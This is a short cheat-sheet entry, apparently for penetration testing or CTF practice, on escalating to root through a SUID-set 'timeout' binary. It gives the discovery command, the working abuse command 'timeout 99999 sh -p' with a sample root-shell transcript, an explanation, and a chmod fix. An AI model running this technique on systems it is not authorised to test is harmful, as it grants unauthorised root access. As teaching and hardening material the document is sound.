# SUID PrivEsc: timeout

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep timeout
```

Expected output:

```text
/usr/bin/timeout
```

# 2. Exploitation
the exploit/abuse command:

```bash
timeout 99999 sh -p
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ timeout 99999 sh -p      <-- shell change

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command: timeout 99999 sh -p

+ timeout -> Because the binary has the SUID bit set, it runs with root privileges (EUID=0). timeout forks a child and executes the given command.

+ 99999 -> Duration the child is allowed to run. Use a very large value so timeout does not kill the shell while you are using it.

+ sh -p -> timeout executes sh as its child; the child inherits the parent's effective UID (EUID=0). By default, shells drop privileges when real UID and effective UID differ; -p tells sh to preserve EUID=0 instead of dropping it.

+ whoami -> Shows root because the shell is running with EUID=0.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /usr/bin/timeout
```
